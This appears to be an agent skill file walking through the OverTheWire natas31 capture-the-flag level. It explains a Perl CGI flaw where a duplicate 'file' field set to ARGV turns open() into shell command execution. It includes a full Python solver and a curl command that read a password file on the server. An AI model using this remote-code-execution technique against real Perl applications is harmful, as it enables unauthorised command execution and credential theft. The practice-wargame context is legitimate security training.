---
name: natas-31
description: Solve OverTheWire natas31 and recover natas32's password. natas31 is a Perl "CSV2HTML" uploader that reads the uploaded file with `my $file = $cgi->param('file'); while (<$file>) {...}`. Submitting the `file` field twice (first a plain value "ARGV", then a real upload) keeps upload('file') true but makes the scalar $file the string "ARGV"; Perl's <ARGV> then feeds the URL query args to open(), and a trailing "|" runs the arg as a shell command (RCE). Input: natas31 username + password. Output: natas32's password, derived live.
---

# natas31 → natas32

## Weakness
`index.pl` (Perl CGI) turns an uploaded CSV into an HTML table:

```perl
my $cgi = CGI->new;
if ($cgi->upload('file')) {
    my $file = $cgi->param('file');
    while (<$file>) {           # diamond read = implicit open()
        ...
    }
}
```

Two Perl "Perl Jam" quirks combine:

1. `upload('file')` returns true if **any** `file` value is a real upload, and
   `param('file')` returns the **list** of all `file` values — scalar assignment
   `my $file = ...` takes the **first** one. So send `file` twice: a plain value
   first, a real file second. `upload` stays true, but `$file` is now the plain
   string.
2. `while (<$file>)` (the diamond operator) is an implicit `open()`. A plain
   string is normally useless as a filehandle — **except** the magic string
   `"ARGV"`. With `$file eq "ARGV"`, `<ARGV>` loops the URL query arguments and
   passes each to `open()`. And Perl's 2-arg `open()` treats a value ending in
   `|` as a **command to execute**.

Result: remote code execution with no `system`/`exec` in the source.

## Approach
Multipart POST to `index.pl` with:
- form field `file` = `ARGV`  (sent FIRST, so `$file` becomes "ARGV")
- form field `file` = a real uploaded file (so `upload('file')` is true)
- URL query string = the command, e.g. `cat /etc/natas_webpass/natas32 |`

`<ARGV>` passes `cat /etc/natas_webpass/natas32 |` to `open()`, which runs it; the
output is printed inside the HTML `<table>` (a `<th>` cell holds the password).

## Run (reachability)
The natas hosts are only reachable from the user's x1c machine
(machineId 2614def8-3f94-4cfb-9d61-3f6a88045151); the box is firewalled off.
Run the solver there. It derives the password live — never hardcoded.

```python
#!/usr/bin/env python3
"""natas31 solver: recover natas32's password live."""
import sys, re, base64, urllib.request, urllib.parse

def main():
    user, pw = sys.argv[1], sys.argv[2]
    cmd = "cat /etc/natas_webpass/natas32 |"
    url = "http://natas31.natas.labs.overthewire.org/index.pl?" + urllib.parse.quote(cmd)
    b = "----natas31boundary"
    body = (
        f"--{b}\r\n"
        'Content-Disposition: form-data; name="file"\r\n\r\n'
        "ARGV\r\n"
        f"--{b}\r\n"
        'Content-Disposition: form-data; name="file"; filename="x.csv"\r\n'
        "Content-Type: text/csv\r\n\r\n"
        "a,b,c\r\n"
        f"--{b}--\r\n"
    ).encode()
    req = urllib.request.Request(url, data=body)
    tok = base64.b64encode(f"{user}:{pw}".encode()).decode()
    req.add_header("Authorization", "Basic " + tok)
    req.add_header("Content-Type", f"multipart/form-data; boundary={b}")
    html = urllib.request.urlopen(req, timeout=30).read().decode("latin-1")
    m = re.search(r"<th>\s*([A-Za-z0-9]{32})", html)
    if not m:
        print("FAILED: no password in output\n" + html, file=sys.stderr)
        sys.exit(1)
    print(m.group(1))

if __name__ == "__main__":
    main()
```

Save as `solve.py` and run:

```
python solve.py natas31 <natas31_password>
```

Pure-curl equivalent (PowerShell on x1c):

```
"a,b,c" | Set-Content -Encoding ascii x.csv
curl.exe -s --user natas31:<pw> \
  -F "file=ARGV" \
  -F "file=@x.csv;filename=x.csv" \
  "http://natas31.natas.labs.overthewire.org/index.pl?cat%20/etc/natas_webpass/natas32%20%7C"
```

The password appears inside the `<th>...</th>` cell of the returned table.

## Verify
Authenticate to natas32 with the recovered password — expect HTTP 200:

```
curl.exe -s -o NUL -w "%{http_code}\n" --user natas32:<recovered> \
  http://natas32.natas.labs.overthewire.org/
```
